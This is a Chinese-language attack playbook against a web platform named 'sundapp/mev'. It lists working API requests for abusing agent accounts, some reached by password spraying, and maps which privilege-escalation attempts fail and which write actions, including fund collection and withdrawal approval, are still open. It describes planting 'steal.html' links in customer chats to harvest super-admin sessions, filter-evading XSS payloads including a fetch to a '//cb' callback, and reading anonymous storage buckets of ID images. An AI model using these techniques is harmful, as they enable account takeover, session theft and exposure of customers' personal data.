# sundapp/mev 族：代理会话 + 聊天发图契约（2026-11 实测）

接 `sundapp-customer-chat-admin-leak.md`。客户 JWT 已拿、超管情报已出之后的下一刀。

## 1. 管理登录字段是「邮箱槽」但值可以是用户名

```
POST /api/auth/login
{"email":"test8889999","password":"Aa147258"}  → 200
{"username":...} / {"user":...}                 → 401 Invalid email or password
```

- 成功体：`{success,name,token,refreshToken}`；JWT `alg=HS256`，`type:"user"`（不是 customer）。
- `GET /api/auth/profile` → `isAdmin:false`，`roles[].name="代理"`，权限数组可到 **80+** 条（客户 CRUD / 客服聊天 / 提现审核 / 质押 / 员工渠道 / 一键归集…）。
- **口径：管理会话 true（代理）≠ 超管 true。** `isAdmin=false` 时 settings/encryption、menus、users 列表常 403。

## 2. 假提权陷阱（必须写进报告）

| 动作 | 现象 | 真值 |
|---|---|---|
| `PUT /api/auth/profile {isAdmin:true, roles:[SUPER_ADMIN ObjectIds]}` | **200** 并换发新 token | profile 再读仍 `isAdmin:false` / 角色仍「代理」；JWT `sub` 甚至会从 ObjectId 变成业务 `id` 字符串 |
| `POST /api/employees` 带 `roles:[超管 ObjectId]` / `isAdmin:true` | **201** 建号成功 | 落库角色被压成 **员工**（`6776350f…`）；新建号可登录但权限 0 |
| `PUT /api/employees/:id` 改自己创建的号到超管/「管理员」`66b6d773…` | 200 | 角色字段仍写回员工 `6776350f…` |
| `PUT /api/employees/:id {password}`（自己创建的） | 200，子号可登录 | 角色仍员工、权限 0；enc 403 |
| `PUT /api/employees/<他人id> {password}` | **403** `只能管理自己创建的渠道账号` | 对象 IDOR 可读 ≠ 可改密 |
| SA 大对象 `proxies[].isAdmin=true` | 字段为 true | 登录后仍是代理权限面，不等于超管会话 |
| `roles[].dataPermissions` 含「设置」`/settings` | 字段在 | `GET /api/settings*` 仍 403（要 isAdmin 或真 `/settings` GET 权） |

不要把「200 + 新 token」或嵌套 `isAdmin` 写成已升超管。
无2FA 代理目录 × 单密宽度喷见 `references/sundapp-no2fa-agent-spray.md`。

## 3. 代理权内高价值面（有会话立刻打）

```
GET  /api/customers?page=&pageSize=     # 注意：limit 参数可能被忽略，以 pageSize 为准；total 即本树上限
GET  /api/employees
GET  /api/wallets                       # 手续费钱包；嵌套 user.creator 常再吐 SUPER_ADMIN 全对象
GET  /api/chats/latest
GET  /api/chats/user-messages?customerId=<oid>
POST /api/chats/add-user-messages {"customerId":"<oid>","message":"…"}   # 见下 §3b
PUT  /api/customers/:id/authorized|/verified|/pause-income|/monitor
POST /api/transfers/:id/collection      # 一键归集；:id 可试 customerOid；报错常吐手续费地址
PUT  /api/withdraws/:id/check           # 提现审核
POST /api/auth/refresh {"refreshToken"} # 续命，少反复 login 撞 429
```

客户列表 `total` 往往只是**本代理树**，不是全站。全站会员仍要超管 / IDOR / 别的面。

`POST .../collection {"amount":1}` 回「请先授权 0x… 使用您的USDC」= **手续费/执行地址 oracle**，不是私钥。详见 `references/sundapp-settings-collection-gates.md`。

### 3b. add-user-messages 批量种链（2026-11）

```
POST /api/chats/add-user-messages
{"customerId":"<customer ObjectId>","message":"验证 https://minio…/steal.html?c=<tail>"}
→ 200 {success:true, data:{…}}
```

- **必填**：`customerId` + `message`（或文案要求的 content）；缺 id → `Customer not found` / 「客户ID和消息…必需」。
- `image` 绝对 URL → `Invalid image`；发图仍走 §4 相对 key。
- **纯 https 链接**可入库（标签型仍拦）→ 超管在客服台点开 = 会话收割面；MinIO 已控时把 payload 放匿名可读前缀。
- **多代理扩 cid**：单代理 `customers` 常只有 2～十几；对无2FA HIT 代理（`123456` 波）**逐个登录拉 customers 并集**再种（本案 8 代理 → 23 cid）。
- 回包 `data.customer` 里出现 `isAdmin`/余额字段 **≠** 嵌套 SUPER_ADMIN 会话；别把「响应里有 isAdmin 字样」写成 ADMIN NEST 战果。真超管嵌套仍看 `user.role=SUPER_ADMIN` / `creator` 大对象。
- `canAddUserMessages`（umi）代理常 true；`canScript`/`POST /scripts` 常 **路由 404**——权限名有 ≠ 路在。

## 4. 聊天发图契约（Invalid image 坑）

```
# 1) 上传
POST /api/upload/frontend  multipart field=file
→ data.signedURL = https://minio2…/fb2025/taskS3Uploads/<ts>-<n>.png?X-Amz-…
  （Credential 段常泄露 AK 名，如 minioadmin）

# 2) 发消息 —— 必须相对 key
POST /api/chats/messages
{"message":"kyc","image":"taskS3Uploads/<ts>-<n>.png"}  → 200，入库后 image 被服务端拼成签名 URL

# 会挂的形态
{"image":"https://minio…/fb2025/taskS3Uploads/….png"}     → 500 Invalid image
{"image":"/fb2025/taskS3Uploads/….png"}                   → 500 Invalid image
{"image":"data:image/png;base64,…"}                       → 500 Invalid image
multipart 直传 chats/messages                              → 400 Message or image is required
SVG/HTML polyglot 当 png 上传                              → 400 Invalid image content（服务端验图）
```

标签型 XSS（`<script>`/`onerror`/`onclick`/`<svg/onload`）→ `Request contains unsafe content`（`body.message` / `body.content` / `body.title`）。
**可入库（软 XSS / 诱饅，2026-11 实测）**：
- 纯 `https://...` 链接（代理 `add-user-messages` 与客户 `chats/messages` 都通）
- 全角 `＜script＞...＜/script＞`
- features `PUT/POST` 的 **`text`** 字段：`{{constructor.constructor("…")()}}`、`` `+fetch("//cb")+` ``（`title`/`icon`/`content` 仍可能被拦）
- 客户发图 KYC：`image=taskS3Uploads/…` 入库后轮询 `isAdminRead`（false=超管未点）

`GET /api/chats/messages` （客户自己发的消息）**仍嵌** 全量 `user=SUPER_ADMIN`。超管对象的 `lastOnline`/`updatedAt` 会随在线刷新——用来判「现在是不是在看后台」，不等于点开了你的会话（`isAdminRead` 才是）。

## 5. MinIO 同机旁路（上传签名 URL 指路）

- `minio2.<brand>` 与 `api.<brand>` **同 IP** 常见；列桶要正确 `Host`，同 IP 换 Host 进不去。
- 桶常匿名 **list+read**；anon PUT/DELETE = 403；`:9000/:9001` 外网常不通。
- 前缀金矿：`idimg_1/` `idimg_2/` `customerService/` `recharge/` `taskS3Uploads/`。
- 桶内可能有前人探针（`HELLO_UPLOAD_TEST_*`、`TASK183-UPLOAD-POC`）——记证据，别当密钥。

详见伞卡 `anonymous-object-storage-access`。

## 6. 「没有其他办法了？」交付模板

先答 **是/否**，再逐条死因（已死）+ 还活的刀。禁止用进度汇报顶替答案。
本族已死常见项：弱口喷密 429、customer→admin Invalid token type、ENCRYPTION_KEY 本地 KPA 0、重置流 404、超管 2FA、MinIO 写 403、profile 假提权。
还活：代理权业务写面、聊天种图等超管点开、桶 OCR/PII、image SSRF、源码泄露、GitHub/Wayback 挖 KEY、源站 root。
